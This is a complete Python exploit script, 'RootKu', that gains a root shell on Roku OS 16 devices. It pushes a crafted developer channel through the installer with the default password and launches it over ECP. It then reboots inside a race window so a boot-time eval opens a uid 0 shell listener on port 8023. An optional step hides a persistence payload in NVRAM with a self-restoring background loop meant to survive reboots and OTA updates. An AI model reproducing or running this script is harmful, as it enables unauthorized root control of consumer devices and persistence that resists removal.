#!/usr/bin/env python3
"""RootKu - one-shot Roku OS 16 root shell on port 8023.

Usage:
  python3 rootku.py <device-ip> [--pass 123456] [--zip rootku.zip]
                    [--delay 4] [--persist] [--no-reboot]

Steps:
  1. POST rootku.zip to the Developer Application Installer  (/plugin_install)
  2. POST /launch/dev  (ECP) and wait until active-app == RootKu
  3. sleep --delay seconds (theme write window), then reboot via /plugin_swup
  4. wait for the boot-time eval to start the embedded shell server on :8023

--persist additionally writes the keepalive payload into
/nvram/bootloop_recovery.cfg through the shell so access survives reboots/OTA.
"""
import argparse
import os
import socket
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))


def curl(*args, timeout=30):
    return subprocess.run(["curl", "-s", "--max-time", str(timeout)] + list(args),
                          capture_output=True, text=True).stdout


def die(msg):
    print("[-] " + msg)
    sys.exit(1)


def port_open(ip, port, t=1.0):
    try:
        s = socket.create_connection((ip, port), t)
        s.close()
        return True
    except OSError:
        return False


def wait_shell(ip, timeout=70):
    t0 = time.time()
    while time.time() - t0 < timeout:
        time.sleep(2)
        if port_open(ip, 8023):
            return True
    return False


def sh(ip, cmd, wait=1.5):
    s = socket.create_connection((ip, 8023), 5)
    time.sleep(0.2)
    s.sendall(cmd.encode() + b"\n")
    time.sleep(wait)
    s.settimeout(2)
    d = b""
    try:
        while True:
            b = s.recv(4096)
            if not b:
                break
            d += b
    except OSError:
        pass
    s.close()
    return d.decode("utf-8", "replace")


def persist(ip, payload_cfg):
    cmd = "cat > /nvram/bootloop_recovery.cfg <<'XEOF'\n" + payload_cfg + "XEOF\n"
    cmd += ("chmod 644 /nvram/bootloop_recovery.cfg; "
            "cp /nvram/bootloop_recovery.cfg /tmp/rc.bak; "
            "(while true; do cmp -s /tmp/rc.bak /nvram/bootloop_recovery.cfg || "
            "cp /tmp/rc.bak /nvram/bootloop_recovery.cfg; sleep 10; done) >/dev/null 2>&1 &\n")
    out = sh(ip, cmd, wait=1.5)
    print("[+] persistence written (keepalive loop started)" if "rc.bak" not in out else out[-200:])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("ip")
    ap.add_argument("--pass", dest="pw", default="123456",
                    help="developer installer password (default 123456)")
    ap.add_argument("--zip", default=os.path.join(HERE, "rootku.zip"))
    ap.add_argument("--delay", type=float, default=4.0,
                    help="seconds between channel launch and reboot (default 4)")
    ap.add_argument("--persist", action="store_true")
    ap.add_argument("--no-reboot", action="store_true")
    a = ap.parse_args()
    ip = a.ip

    if not os.path.exists(a.zip):
        die("zip not found: %s (run build_rootku.sh first)" % a.zip)

    # 0. sanity: ECP + dev mode
    info = curl("http://%s:8060/query/device-info" % ip, timeout=4)
    if "micro" not in info and "device-info" not in info and "<" not in info:
        die("no ECP at %s:8060 (wrong IP, or device offline)" % ip)
    if "<developer-enabled>true" not in info.replace("\n", ""):
        print("[!] developer-enabled is not true — enable dev mode first:")
        print("    remote: Home Home Home Up Up Right Left Right Left Right")
    sw = (info.split("<software-version>")[-1].split("<")[0] if "<software-version>" in info else "?")
    print("[*] target %s  OS %s" % (ip, sw))

    # 1. install
    code = curl("--digest", "-u", "rokudev:" + a.pw, "-F", "archive=@" + a.zip,
                "-F", "mysubmit=Install", "-o", "/dev/null", "-w", "%{http_code}",
                "http://%s:80/plugin_install" % ip, timeout=60)
    print("[*] /plugin_install -> HTTP %s" % code)
    if code not in ("200",):
        die("install failed (check developer mode / password)")
    time.sleep(2)

    # 2. launch dev channel
    code = curl("-X", "POST", "-o", "/dev/null", "-w", "%{http_code}",
                "http://%s:8060/launch/dev" % ip, timeout=5)
    print("[*] /launch/dev -> HTTP %s" % code)

    active = False
    for i in range(8):
        time.sleep(1)
        app = curl("http://%s:8060/query/active-app" % ip, timeout=3)
        if "RootKu" in app:
            active = True
            print("[*] active-app = RootKu (%ds)" % (i + 1))
            break
    if not active:
        print("[!] RootKu not seen as active app (continuing anyway)")

    # 3. reboot inside the theme-write window
    time.sleep(a.delay)
    if not a.no_reboot:
        code = curl("--digest", "-u", "rokudev:" + a.pw, "-X", "POST",
                    "-F", "mysubmit=Reboot", "-o", "/dev/null", "-w", "%{http_code}",
                    "http://%s:80/plugin_swup" % ip, timeout=10)
        print("[*] /plugin_swup Reboot -> HTTP %s" % code)
        print("[*] waiting for root shell on :8023 ...")
        if not wait_shell(ip, timeout=70):
            die("8023 did not open. Retry (theme/reboot race) — bump build_version in manifest and re-run")
        print("[+] ROOT SHELL: nc %s 8023   (uid=0)" % ip)
    else:
        print("[*] skipped reboot")

    if a.persist:
        p = os.path.join(HERE, "assets", "second")
        if os.path.exists(p):
            cfg = open(p).read()
        else:
            import zipfile
            with zipfile.ZipFile(a.zip) as z:
                cfg = z.read("assets/second").decode()
        persist(ip, cfg)

    print("done")


if __name__ == "__main__":
    main()
